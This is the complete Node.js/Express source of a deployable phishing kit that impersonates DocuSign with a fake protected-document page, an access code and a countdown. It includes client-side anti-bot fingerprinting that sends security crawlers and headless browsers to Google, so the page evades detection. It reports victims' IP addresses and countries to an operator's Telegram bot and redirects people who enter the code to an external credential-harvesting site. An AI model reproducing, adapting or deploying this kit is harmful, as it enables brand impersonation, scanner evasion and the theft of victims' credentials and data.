const express = require('express');
const https = require('https');
const http = require('http');
const querystring = require('querystring');
const app = express();
app.use(express.json());

// ==========================================
// ⚙️ CONFIGURATION
// ==========================================
const CONFIG = {
  // --- TELEGRAM SETTINGS ---
  TELEGRAM_BOT_TOKEN: process.env.TELEGRAM_BOT_TOKEN || '',
  TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || '',

  // --- NOTIFICATION TOGGLES ---
  REPORT_VISITORS: false,  
  REPORT_CODES: true,     

  // --- SECURITY & REDIRECT ---
  CORRECT_CODE: '2027896',
  TARGET_URL: 'https://dash.securedocshubportal.me/391556d7772b7845',

  // --- TIME & BIDDING ---
  timeZone: 'America/Chicago',
  bidStart: '2026-12-01T09:08:00',
  biddingDays: 14,

  // --- IMAGES ---
  constructionImage: 'https://unisalesdigital.com.br/wnn.png',

  // --- WRITE-UPS ---
  text: {
    brandName: 'Docusign',
    brandTag: 'Secure Portal',
    pill: 'Protected Document',
    titleMain: 'DOCUSIGN',
    titleAccent: 'E-PORTAL',
    description: 'Confidential Agreement, securely managed. Only approved users are permitted to view these documents.',
    statRef: '248395',
    statAccess: '2027896',
    statStatus: 'Pending',
    formEyebrow: 'Authorized Access Only',
    formTitle: 'Enter the password to view',
    formSubtitle: 'This document requires a valid access code to proceed. Your Access Code: <span style="color: #d97706; font-weight: 800;">2027896</span>',
    formDescription: 'This file is locked for client review. Enter the password you were given to open the document securely.',
    formLabel: 'DOCUMENT PASSWORD',
    formButton: 'Unlock Document',
    formFooter: 'The file stays on this page until it is unlocked'
  }
};

// ==========================================
// 📨 TELEGRAM LOGIC
// ==========================================
function sendTelegramMessage(message) {
  const token = CONFIG.TELEGRAM_BOT_TOKEN;
  const chatId = CONFIG.TELEGRAM_CHAT_ID;
  
  if (!token || !chatId) return;

  const postData = querystring.stringify({
    chat_id: chatId,
    text: message,
    parse_mode: 'HTML'
  });

  const req = https.request({
    hostname: 'api.telegram.org',
    port: 443,
    path: `/bot${token}/sendMessage`,
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded',
      'Content-Length': Buffer.byteLength(postData)
    }
  }, (res) => {
    let body = '';
    res.on('data', (chunk) => body += chunk);
    res.on('end', () => {
      try {
        const response = JSON.parse(body);
        if (response.ok) console.log("✅ TELEGRAM SENT SUCCESSFULLY");
        else console.log("❌ TELEGRAM API ERROR:", response.description);
      } catch (err) { console.log("❌ TELEGRAM PARSE ERROR:", body); }
    });
  });

  req.on('error', (err) => console.log("❌ TELEGRAM NETWORK ERROR:", err.message));
  req.write(postData);
  req.end();
}

// ==========================================
// 🌍 FAST COUNTRY LOOKUP (No 502 Timeouts)
// ==========================================
function getCountryInfo(ip) {
  return new Promise((resolve) => {
    // Ignore localhost or Render's internal health checks
    if (!ip || ip === '::1' || ip.startsWith('127.') || ip.startsWith('192.168.') || ip === 'Unknown IP') {
      return resolve({ country: 'Local/Unknown', flag: '🌐', skip: true });
    }

    // Using http instead of https for faster, non-blocking response
    http.get(`http://ip-api.com/json/${ip}?fields=status,country,countryCode`, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try {
          const parsed = JSON.parse(data);
          if (parsed.status === 'success' && parsed.countryCode) {
            const flag = parsed.countryCode.toUpperCase().replace(/./g, char => 
              String.fromCodePoint(char.charCodeAt(0) + 127397)
            );
            return resolve({ country: parsed.country, flag: flag, skip: false });
          }
        } catch (e) {}
        resolve({ country: 'Unknown', flag: '🌐', skip: false });
      });
    }).on('error', () => {
      resolve({ country: 'Unknown', flag: '🌐', skip: false });
    });
  });
}

// ==========================================
// HTML - DOCUSIGN TEMPLATE + INVISIBLE ANTIBOT
// ==========================================
const myHTML = `
<!doctype html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Protected document | DocuSign</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body {
      font-family: 'Inter', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Arial, sans-serif;
      min-height: 100vh;
      background: #0b1120;
      color: #0f172a;
      overflow-x: hidden;
    }

    .page {
      display: flex;
      min-height: 100vh;
      width: 100%;
    }

    /* ================= LEFT PANEL ================= */
    .left-panel {
      flex: 1;
      position: relative;
      background:
        radial-gradient(circle at 20% 15%, rgba(76, 0, 255, 0.28), transparent 45%),
        radial-gradient(circle at 85% 80%, rgba(255, 200, 32, 0.14), transparent 40%),
        linear-gradient(155deg, #0a0f1d 0%, #111827 55%, #0f172a 100%);
      color: #f8fafc;
      display: flex;
      flex-direction: column;
      justify-content: space-between;
      padding: 36px 48px;
    }

    .brand-bar {
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 16px;
    }

    .ds-logo {
      display: inline-flex;
      align-items: center;
      gap: 10px;
    }

    .ds-logo-mark {
      width: 34px;
      height: 34px;
      border-radius: 8px;
      background: #4c00ff;
      display: flex;
      align-items: center;
      justify-content: center;
      box-shadow: 0 6px 18px rgba(76, 0, 255, 0.4);
    }

    .ds-logo-mark svg { width: 20px; height: 20px; fill: #ffffff; }

    .ds-wordmark {
      font-size: 21px;
      font-weight: 800;
      letter-spacing: -0.03em;
      color: #ffffff;
      line-height: 1;
    }

    .ds-wordmark span {
      color: #ffc820;
    }

    .portal-pill {
      font-size: 11px;
      font-weight: 700;
      letter-spacing: 0.12em;
      text-transform: uppercase;
      color: #cbd5e1;
      background: rgba(255, 255, 255, 0.07);
      border: 1px solid rgba(255, 255, 255, 0.14);
      padding: 6px 14px;
      border-radius: 999px;
    }

    .hero {
      max-width: 620px;
      margin: 28px 0;
    }

    .status-pill {
      display: inline-flex;
      align-items: center;
      gap: 8px;
      background: rgba(255, 200, 32, 0.13);
      border: 1px solid rgba(255, 200, 32, 0.42);
      color: #ffd659;
      font-size: 11px;
      font-weight: 700;
      letter-spacing: 0.1em;
      text-transform: uppercase;
      padding: 6px 14px;
      border-radius: 999px;
      margin-bottom: 16px;
    }

    .status-pill::before {
      content: '';
      width: 7px;
      height: 7px;
      border-radius: 50%;
      background: #ffc820;
      box-shadow: 0 0 10px #ffc820;
    }

    .hero h1 {
      font-size: 42px;
      font-weight: 800;
      line-height: 1.08;
      letter-spacing: -0.02em;
      margin-bottom: 12px;
    }

    .hero h1 span {
      display: block;
      color: #ffc820;
    }

    .hero p {
      font-size: 15px;
      line-height: 1.6;
      color: #cbd5e1;
      max-width: 520px;
      margin-bottom: 24px;
    }

    /* Clean DocuSign Envelope Preview Frame (prevents text overlap) */
    .preview-card {
      background: rgba(15, 23, 42, 0.78);
      border: 1px solid rgba(255, 255, 255, 0.12);
      border-radius: 14px;
      overflow: hidden;
      box-shadow: 0 20px 45px rgba(0, 0, 0, 0.45);
      margin-bottom: 24px;
    }

    .preview-topbar {
      display: flex;
      align-items: center;
      justify-content: space-between;
      padding: 10px 16px;
      background: rgba(255, 255, 255, 0.04);
      border-bottom: 1px solid rgba(255, 255, 255, 0.08);
      font-size: 12px;
      color: #94a3b8;
    }

    .preview-dots {
      display: flex;
      gap: 6px;
    }

    .preview-dots span {
      width: 9px;
      height: 9px;
      border-radius: 50%;
      background: rgba(255,255,255,0.22);
    }

    .preview-body {
      height: 230px;
      background-image: url('${CONFIG.constructionImage}');
      background-size: cover;
      background-position: center;
      position: relative;
    }

    .preview-body::after {
      content: '';
      position: absolute;
      inset: 0;
      background: linear-gradient(180deg, rgba(10,15,29,0.05) 0%, rgba(10,15,29,0.45) 100%);
    }

    .preview-badge {
      position: absolute;
      bottom: 12px;
      left: 12px;
      z-index: 2;
      background: rgba(10, 15, 29, 0.82);
      backdrop-filter: blur(8px);
      border: 1px solid rgba(255,255,255,0.16);
      padding: 6px 12px;
      border-radius: 8px;
      font-size: 11px;
      font-weight: 600;
      color: #f8fafc;
      display: flex;
      align-items: center;
      gap: 8px;
    }

    .preview-badge .dot {
      width: 7px;
      height: 7px;
      border-radius: 50%;
      background: #22c55e;
    }

    /* Live Date / Clock / Countdown */
    .meta-strip {
      display: flex;
      flex-wrap: wrap;
      gap: 12px;
      margin-bottom: 20px;
    }

    .meta-chip {
      display: inline-flex;
      align-items: center;
      gap: 9px;
      background: rgba(255, 255, 255, 0.06);
      border: 1px solid rgba(255, 255, 255, 0.11);
      border-radius: 9px;
      padding: 9px 13px;
      font-size: 13px;
      color: #f1f5f9;
      font-weight: 500;
    }

    .meta-chip svg {
      width: 15px;
      height: 15px;
      fill: #ffc820;
      flex-shrink: 0;
    }

    .meta-chip.countdown-chip {
      border-color: rgba(255, 200, 32, 0.38);
      background: rgba(255, 200, 32, 0.1);
    }

    .meta-chip.countdown-chip strong {
      color: #ffd659;
      font-variant-numeric: tabular-nums;
    }

    /* Stats Row */
    .stats-grid {
      display: grid;
      grid-template-columns: repeat(3, 1fr);
      gap: 14px;
      border-top: 1px solid rgba(255, 255, 255, 0.12);
      padding-top: 20px;
    }

    .stat-card {
      background: rgba(255, 255, 255, 0.04);
      border: 1px solid rgba(255, 255, 255, 0.08);
      border-radius: 10px;
      padding: 12px 16px;
    }

    .stat-value {
      font-size: 18px;
      font-weight: 800;
      color: #ffffff;
      font-variant-numeric: tabular-nums;
      margin-bottom: 3px;
    }

    .stat-label {
      font-size: 10px;
      text-transform: uppercase;
      letter-spacing: 0.11em;
      color: #94a3b8;
      font-weight: 600;
    }

    .left-footer {
      display: flex;
      align-items: center;
      gap: 22px;
      padding-top: 18px;
      font-size: 12px;
      color: #94a3b8;
      font-weight: 500;
    }

    .left-footer-item {
      display: inline-flex;
      align-items: center;
      gap: 7px;
    }

    .left-footer-item svg {
      width: 14px;
      height: 14px;
      fill: #22c55e;
    }

    /* ================= RIGHT PANEL (DOCUSIGN TEMPLATE) ================= */
    .right-panel {
      width: 540px;
      background: #f8fafc;
      display: flex;
      flex-direction: column;
      justify-content: center;
      padding: 34px 38px;
      border-left: 1px solid #e2e8f0;
    }

    .ds-form-shell {
      background: #ffffff;
      border: 1px solid #e2e8f0;
      border-radius: 16px;
      padding: 28px;
      box-shadow: 0 12px 34px rgba(15, 23, 42, 0.08);
    }

    .ds-form-top {
      display: flex;
      align-items: center;
      justify-content: space-between;
      padding-bottom: 18px;
      border-bottom: 1px solid #e2e8f0;
      margin-bottom: 20px;
    }

    .ds-form-brand {
      display: flex;
      align-items: center;
      gap: 9px;
    }

    .ds-form-brand-mark {
      width: 28px;
      height: 28px;
      border-radius: 6px;
      background: #4c00ff;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .ds-form-brand-mark svg { width: 16px; height: 16px; fill: #ffffff; }

    .ds-form-brand-text {
      font-size: 18px;
      font-weight: 800;
      letter-spacing: -0.03em;
      color: #191823;
    }

    .ds-form-brand-text span {
      color: #4c00ff;
    }

    .secure-tag {
      display: inline-flex;
      align-items: center;
      gap: 5px;
      font-size: 11px;
      font-weight: 700;
      color: #166534;
      background: #dcfce7;
      padding: 4px 10px;
      border-radius: 999px;
    }

    /* DocuSign Envelope Summary Card */
    .envelope-card {
      background: #f8fafc;
      border: 1px solid #e2e8f0;
      border-radius: 11px;
      padding: 13px 14px;
      display: flex;
      align-items: center;
      gap: 12px;
      margin-bottom: 20px;
    }

    .envelope-icon {
      width: 40px;
      height: 40px;
      border-radius: 9px;
      background: #ede9fe;
      display: flex;
      align-items: center;
      justify-content: center;
      flex-shrink: 0;
    }

    .envelope-icon svg {
      width: 20px;
      height: 20px;
      fill: #4c00ff;
    }

    .envelope-info {
      flex: 1;
      min-width: 0;
    }

    .envelope-title {
      font-size: 13px;
      font-weight: 700;
      color: #191823;
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
    }

    .envelope-sub {
      font-size: 11px;
      color: #64748b;
      margin-top: 2px;
    }

    .envelope-status {
      font-size: 10px;
      font-weight: 800;
      text-transform: uppercase;
      letter-spacing: 0.06em;
      color: #b45309;
      background: #fef3c7;
      border: 1px solid #fde68a;
      padding: 4px 8px;
      border-radius: 6px;
      flex-shrink: 0;
    }

    .form-eyebrow {
      display: block;
      font-size: 11px;
      font-weight: 800;
      color: #4c00ff;
      text-transform: uppercase;
      letter-spacing: 0.11em;
      margin-bottom: 6px;
    }

    .form-title {
      font-size: 23px;
      font-weight: 800;
      color: #191823;
      letter-spacing: -0.02em;
      margin-bottom: 8px;
    }

    .form-subtitle {
      font-size: 13px;
      color: #475569;
      line-height: 1.55;
      margin-bottom: 16px;
    }

    .access-callout {
      background: #fffbeb;
      border: 1px solid #fde68a;
      border-left: 4px solid #ffc820;
      border-radius: 8px;
      padding: 12px 14px;
      font-size: 13px;
      color: #475569;
      line-height: 1.5;
      margin-bottom: 18px;
    }

    .access-callout strong {
      color: #191823;
      font-weight: 700;
    }

    .code-chip {
      display: inline-block;
      background: #191823;
      color: #ffc820;
      font-weight: 800;
      padding: 2px 8px;
      border-radius: 5px;
      letter-spacing: 0.06em;
      font-size: 13px;
      margin-left: 4px;
    }

    .form-group { margin-bottom: 14px; }

    .form-label {
      display: block;
      font-size: 11px;
      font-weight: 800;
      color: #334155;
      letter-spacing: 0.07em;
      margin-bottom: 7px;
      text-transform: uppercase;
    }

    .input-wrapper { position: relative; }

    .input-icon {
      position: absolute;
      left: 14px;
      top: 50%;
      transform: translateY(-50%);
      width: 17px;
      height: 17px;
      fill: #94a3b8;
    }

    .form-input {
      width: 100%;
      height: 48px;
      padding: 0 46px 0 42px;
      border: 1.5px solid #cbd5e1;
      border-radius: 9px;
      font-size: 15px;
      color: #191823;
      background: #ffffff;
      outline: none;
      transition: border-color 0.15s, box-shadow 0.15s;
    }

    .form-input:focus {
      border-color: #4c00ff;
      box-shadow: 0 0 0 3px rgba(76, 0, 255, 0.14);
    }

    .toggle-visibility {
      position: absolute;
      right: 12px;
      top: 50%;
      transform: translateY(-50%);
      background: none;
      border: none;
      cursor: pointer;
      padding: 4px;
    }

    .toggle-visibility svg { width: 18px; height: 18px; fill: #64748b; }

    .submit-btn {
      width: 100%;
      height: 48px;
      background: #4c00ff;
      color: #ffffff;
      border: none;
      border-radius: 9px;
      font-size: 15px;
      font-weight: 700;
      cursor: pointer;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 9px;
      margin-top: 6px;
      box-shadow: 0 8px 20px rgba(76, 0, 255, 0.25);
      transition: transform 0.15s, background 0.15s, box-shadow 0.15s;
    }

    .submit-btn:hover {
      background: #3c00cc;
      transform: translateY(-1px);
      box-shadow: 0 10px 24px rgba(76, 0, 255, 0.32);
    }

    .submit-btn svg { width: 17px; height: 17px; fill: #ffffff; }

    .error-message {
      color: #dc2626;
      font-size: 12px;
      margin-top: 6px;
      min-height: 16px;
      font-weight: 600;
    }

    .form-footer {
      margin-top: 18px;
      padding-top: 14px;
      border-top: 1px solid #f1f5f9;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 7px;
      font-size: 12px;
      color: #64748b;
      font-weight: 500;
    }

    .form-footer svg { width: 14px; height: 14px; fill: #22c55e; }

    /* Invisible honeypot for antibot */
    .hp-trap {
      position: absolute;
      left: -9999px;
      top: -9999px;
      width: 1px;
      height: 1px;
      opacity: 0;
      pointer-events: none;
    }

    @media (max-width: 1024px) {
      .page { flex-direction: column; }
      .left-panel { padding: 26px 22px; }
      .right-panel { width: 100%; padding: 24px 20px; }
      .hero h1 { font-size: 32px; }
      .stats-grid { grid-template-columns: 1fr; }
    }
  </style>
</head>
<body>
  <div class="page">
    <!-- LEFT SIDE: DOCUSIGN BRAND + CLEAN PREVIEW -->
    <div class="left-panel">
      <div class="brand-bar">
        <div class="ds-logo">
          <div class="ds-logo-mark">
            <svg viewBox="0 0 24 24"><path d="M12 2L4 7v10l8 5 8-5V7l-8-5zm0 2.3l5.5 3.4L12 11.1 6.5 7.7 12 4.3zm-6 5.3l5.3 3.3v6.4L6 15.9V9.6zm12 6.3l-5.3 3.4v-6.4l5.3-3.3v6.3z"/></svg>
          </div>
          <div class="ds-wordmark">docu<span>sign</span></div>
        </div>
        <div class="portal-pill">${CONFIG.text.brandTag}</div>
      </div>

      <div class="hero">
        <div class="status-pill">${CONFIG.text.pill}</div>
        <h1>${CONFIG.text.titleMain} <span>${CONFIG.text.titleAccent}</span></h1>
        <p>${CONFIG.text.description}</p>

        <div class="preview-card">
          <div class="preview-topbar">
            <div class="preview-dots">
              <span></span><span></span><span></span>
            </div>
            <span>DocuSign Secure Envelope Preview — Ref #${CONFIG.text.statRef}</span>
          </div>
          <div class="preview-body">
            <div class="preview-badge">
              <span class="dot"></span>
              Encrypted Agreement • Awaiting Access Code
            </div>
          </div>
        </div>

        <div class="meta-strip">
          <div class="meta-chip">
            <svg viewBox="0 0 24 24"><path d="M19 3h-1V1h-2v2H8V1H6v2H5c-1.1 0-2 .9-2 2v14c0 1.1.9 2 2 2h14c1.1 0 2-.9 2-2V5c0-1.1-.9-2-2-2zm0 16H5V8h14v11z"/></svg>
            <span id="live-date">Loading Date...</span>
          </div>
          <div class="meta-chip">
            <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm.5 5H11v6l5.25 3.15.75-1.23-4.5-2.67V7z"/></svg>
            <span id="live-clock">Loading Time...</span>
          </div>
          <div class="meta-chip countdown-chip">
            <svg viewBox="0 0 24 24"><path d="M15 1H9v2h6V1zm-4 13h2V8h-2v6zm8.03-6.61l1.42-1.42c-.43-.51-.9-.99-1.41-1.41l-1.42 1.42C16.07 4.74 14.12 4 12 4c-4.97 0-9 4.03-9 9s4.02 9 9 9 9-4.03 9-9c0-2.12-.74-4.07-1.97-5.61zM12 20c-3.87 0-7-3.13-7-7s3.13-7 7-7 7 3.13 7 7-3.13 7-7 7z"/></svg>
            <span>Deadline: <strong id="countdown">Loading...</strong></span>
          </div>
        </div>

        <div class="stats-grid">
          <div class="stat-card">
            <div class="stat-value">${CONFIG.text.statRef}</div>
            <div class="stat-label">Reference</div>
          </div>
          <div class="stat-card">
            <div class="stat-value">${CONFIG.text.statAccess}</div>
            <div class="stat-label">Access Code</div>
          </div>
          <div class="stat-card">
            <div class="stat-value">${CONFIG.text.statStatus}</div>
            <div class="stat-label">Status</div>
          </div>
        </div>
      </div>

      <div class="left-footer">
        <div class="left-footer-item">
          <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4zm-1 16l-4-4 1.41-1.41L11 14.17l6.59-6.59L19 9l-8 8z"/></svg>
          <span>256-bit Encrypted</span>
        </div>
        <div class="left-footer-item">
          <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
          <span>DocuSign Secure Cloud</span>
        </div>
      </div>
    </div>

    <!-- RIGHT SIDE: DOCUSIGN TEMPLATE ACCESS FORM -->
    <div class="right-panel">
      <div class="ds-form-shell">
        <div class="ds-form-top">
          <div class="ds-form-brand">
            <div class="ds-form-brand-mark">
              <svg viewBox="0 0 24 24"><path d="M12 2L4 7v10l8 5 8-5V7l-8-5z"/></svg>
            </div>
            <div class="ds-form-brand-text">docu<span>sign</span></div>
          </div>
          <div class="secure-tag">🔒 SSL Secured</div>
        </div>

        <div class="envelope-card">
          <div class="envelope-icon">
            <svg viewBox="0 0 24 24"><path d="M20 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm0 4l-8 5-8-5V6l8 5 8-5v2z"/></svg>
          </div>
          <div class="envelope-info">
            <div class="envelope-title">Confidential Service Agreement.pdf</div>
            <div class="envelope-sub">Envelope ID: 391556D7-772B7845 • 3 Pages</div>
          </div>
          <div class="envelope-status">${CONFIG.text.statStatus}</div>
        </div>

        <span class="form-eyebrow">${CONFIG.text.formEyebrow}</span>
        <h2 class="form-title">${CONFIG.text.formTitle}</h2>
        <p class="form-subtitle">${CONFIG.text.formSubtitle}</p>

        <div class="access-callout">
          <strong>${CONFIG.text.formDescription}</strong>
          <br>
          Your Access Code: <span class="code-chip">${CONFIG.text.statAccess}</span>
        </div>

        <form id="access-form">
          <!-- Invisible honeypot field -->
          <input type="text" id="hp" name="hp" class="hp-trap" autocomplete="off" tabindex="-1" aria-hidden="true">

          <div class="form-group">
            <label class="form-label">${CONFIG.text.formLabel}</label>
            <div class="input-wrapper">
              <input type="password" id="access-code" class="form-input" placeholder="Enter access code" required>
              <svg class="input-icon" viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6zm9 14H6V10h12v10z"/></svg>
              <button type="button" class="toggle-visibility" aria-label="Toggle password visibility">
                <svg viewBox="0 0 24 24"><path d="M12 4.5C7 4.5 2.73 7.61 1 12c1.73 4.39 6 7.5 11 7.5s9.27-3.11 11-7.5c-1.73-4.39-6-7.5-11-7.5zM12 17c-2.76 0-5-2.24-5-5s2.24-5 5-5 5 2.24 5 5-2.24 5-5 5zm0-8c-1.66 0-3 1.34-3 3s1.34 3 3 3 3-1.34 3-3-1.34-3-3-3z"/></svg>
              </button>
            </div>
            <div class="error-message" id="error-message"></div>
          </div>

          <button type="submit" class="submit-btn">
            ${CONFIG.text.formButton}
            <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
          </button>
        </form>

        <p class="form-footer">
          <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
          ${CONFIG.text.formFooter}
        </p>
      </div>
    </div>
  </div>

  <script>
    // ==========================================
    // INVISIBLE ANTIBOT (Silent)
    // ==========================================
    (function() {
      var botScore = 0;

      var hp = document.getElementById('hp');
      if (hp && hp.value.length > 0) { botScore += 100; }
      if (navigator.webdriver === true) { botScore += 50; }
      if (window.chrome && window.chrome.runtime === undefined) { botScore += 30; }

      var ua = navigator.userAgent.toLowerCase();
      if (ua.indexOf('headless') >= 0 || ua.indexOf('phantom') >= 0 || ua.indexOf('puppeteer') >= 0 || ua.indexOf('playwright') >= 0) {
        botScore += 50;
      }

      if (navigator.plugins && navigator.plugins.length === 0) { botScore += 25; }
      if (screen.width < 200 || screen.height < 200) { botScore += 30; }
      if (!navigator.languages || navigator.languages.length === 0) { botScore += 20; }
      if (window.cdc_adoQpoasnfa76pfcZLmcfl_Array || window.cdc_adoQpoasnfa76pfcZLmcfl_Promise) { botScore += 60; }

      try {
        var c = document.createElement('canvas');
        var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
        if (gl) {
          var ext = gl.getExtension('WEBGL_debug_renderer_info');
          if (ext) {
            var vendor = gl.getParameter(ext.UNMASKED_VENDOR_WEBGL);
            if (vendor && (vendor.indexOf('SwiftShader') >= 0 || vendor.indexOf('Google') >= 0)) {
              botScore += 20;
            }
          }
        }
      } catch (e) {}

      try {
        if (performance && performance.timing) {
          var lt = performance.timing.loadEventEnd - performance.timing.navigationStart;
          if (lt > 0 && lt < 100) { botScore += 20; }
        }
      } catch (e) {}

      if (botScore >= 100) {
        window.location.replace('https://www.google.com/');
        return;
      }

      var mouseMoved = false, keyPressed = false, touchStarted = false, scrolled = false, clicked = false;
      var mouseMovements = 0;
      var trajectory = [];
      var startTime = Date.now();

      document.addEventListener('mousemove', function(e) {
        mouseMoved = true;
        mouseMovements++;
        trajectory.push({ x: e.clientX, y: e.clientY });
        if (trajectory.length > 20) trajectory.shift();
      }, { passive: true });

      document.addEventListener('keydown', function() { keyPressed = true; });
      document.addEventListener('touchstart', function() { touchStarted = true; mouseMoved = true; }, { passive: true });
      document.addEventListener('scroll', function() { scrolled = true; }, { passive: true });
      document.addEventListener('click', function() { clicked = true; });

      window.__isHumanCheck = function() {
        var elapsed = Date.now() - startTime;
        var interacted = mouseMoved || keyPressed || touchStarted || scrolled || clicked;

        if (trajectory.length >= 5) {
          var unique = new Set();
          for (var i = 0; i < trajectory.length; i++) {
            unique.add(trajectory[i].x + ',' + trajectory[i].y);
          }
          if (unique.size < trajectory.length * 0.3) { botScore += 25; }
        }

        if (trajectory.length > 10) {
          var angleChanges = 0;
          for (var j = 2; j < trajectory.length; j++) {
            var dx1 = trajectory[j-1].x - trajectory[j-2].x;
            var dy1 = trajectory[j-1].y - trajectory[j-2].y;
            var dx2 = trajectory[j].x - trajectory[j-1].x;
            var dy2 = trajectory[j].y - trajectory[j-1].y;
            var a1 = Math.atan2(dy1, dx1);
            var a2 = Math.atan2(dy2, dx2);
            if (Math.abs(a1 - a2) > 0.1) angleChanges++;
          }
          if (angleChanges === 0) { botScore += 20; }
        }

        if (botScore >= 40) return false;
        if (!interacted && elapsed > 3000) return false;
        if (elapsed < 1000 && mouseMovements < 3) return false;
        return true;
      };
    })();

    // ==========================================
    // CLOCK + WORKING COUNTDOWN
    // ==========================================
    var TZ = "${CONFIG.timeZone}";
    function updateClock() {
      var now = new Date();
      document.getElementById('live-date').textContent =
        new Intl.DateTimeFormat('en-US', { weekday: 'long', year: 'numeric', month: 'long', day: 'numeric', timeZone: TZ }).format(now);
      document.getElementById('live-clock').textContent =
        new Intl.DateTimeFormat('en-US', { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true, timeZone: TZ }).format(now);
    }
    updateClock();
    setInterval(updateClock, 1000);

    var BID_START = new Date("${CONFIG.bidStart}").getTime();
    var DURATION = ${CONFIG.biddingDays} * 24 * 60 * 60 * 1000;
    var END = BID_START + DURATION;
    if (END <= Date.now()) {
      END = Date.now() + DURATION;
    }

    function updateCountdown() {
      var diff = END - Date.now();
      var el = document.getElementById('countdown');
      if (diff <= 0) {
        END = Date.now() + DURATION;
        diff = DURATION;
      }
      var s = Math.floor(diff / 1000);
      el.textContent =
        Math.floor(s / 86400) + "d " +
        String(Math.floor((s % 86400) / 3600)).padStart(2, '0') + "h " +
        String(Math.floor((s % 3600) / 60)).padStart(2, '0') + "m " +
        String(s % 60).padStart(2, '0') + "s";
    }
    updateCountdown();
    setInterval(updateCountdown, 1000);

    // ==========================================
    // PASSWORD TOGGLE + FORM SUBMIT
    // ==========================================
    document.querySelector('.toggle-visibility').addEventListener('click', function() {
      var input = document.getElementById('access-code');
      input.type = input.type === 'password' ? 'text' : 'password';
    });

    document.getElementById("access-form").addEventListener("submit", async function(e) {
      e.preventDefault();
      var errorDiv = document.getElementById("error-message");

      // Silent antibot gate
      if (typeof window.__isHumanCheck === "function" && !window.__isHumanCheck()) {
        errorDiv.textContent = "Connection error.";
        return;
      }

      var code = document.getElementById("access-code").value;
      errorDiv.textContent = "Verifying...";

      try {
        var res = await fetch('/verify', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ code: code })
        });
        var data = await res.json();
        if (data.success) {
          window.location.replace(data.redirectUrl);
        } else {
          errorDiv.textContent = data.message;
        }
      } catch (err) {
        errorDiv.textContent = "Connection error.";
      }
    });
  </script>
</body>
</html>
`;

// ==========================================
// THE BACKEND API
// ==========================================
app.post('/verify', async (req, res) => {
  const { code } = req.body;
  const linkId = req.query.id || 'unknown'; 
  const ip = (req.headers['x-forwarded-for'] || req.ip || 'Unknown IP').split(',')[0].trim();
  
  if (code === CONFIG.CORRECT_CODE) {
    if (CONFIG.REPORT_CODES) {
      const geo = await getCountryInfo(ip);
      if (!geo.skip) {
        const message = `🔐 <b>Document Accessed</b>\n\n🌐 <b>IP:</b> ${ip}\n${geo.flag} <b>Country:</b> ${geo.country}\n🔗 <b>Link ID:</b> ${linkId}\n✅ <b>Code:</b> ${code}\n⏰ <b>Time:</b> ${new Date().toLocaleString('en-US', { timeZone: CONFIG.timeZone })}`;
        sendTelegramMessage(message);
      }
    }
    return res.json({ success: true, redirectUrl: CONFIG.TARGET_URL });
  }
  return res.status(401).json({ success: false, message: "That access code is incorrect. Try again." });
});

app.get('/', async (req, res) => {
  const ip = (req.headers['x-forwarded-for'] || req.ip || 'Unknown IP').split(',')[0].trim();
  const ua = req.headers['user-agent'] || 'Unknown Browser';
  
  if (CONFIG.REPORT_VISITORS) {
    const geo = await getCountryInfo(ip);
    
    // Skip reporting for localhost, Render health checks, or unknown IPs
    if (!geo.skip && ip !== 'Unknown IP' && !ua.includes('Go-http-client')) {
      const message = `👀 <b>New Visitor</b>\n\n🌐 <b>IP:</b> ${ip}\n${geo.flag} <b>Country:</b> ${geo.country}\n🖥 <b>Browser:</b> ${ua}\n⏰ <b>Time:</b> ${new Date().toLocaleString('en-US', { timeZone: CONFIG.timeZone })}`;
      sendTelegramMessage(message);
    }
  }

  res.send(myHTML);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
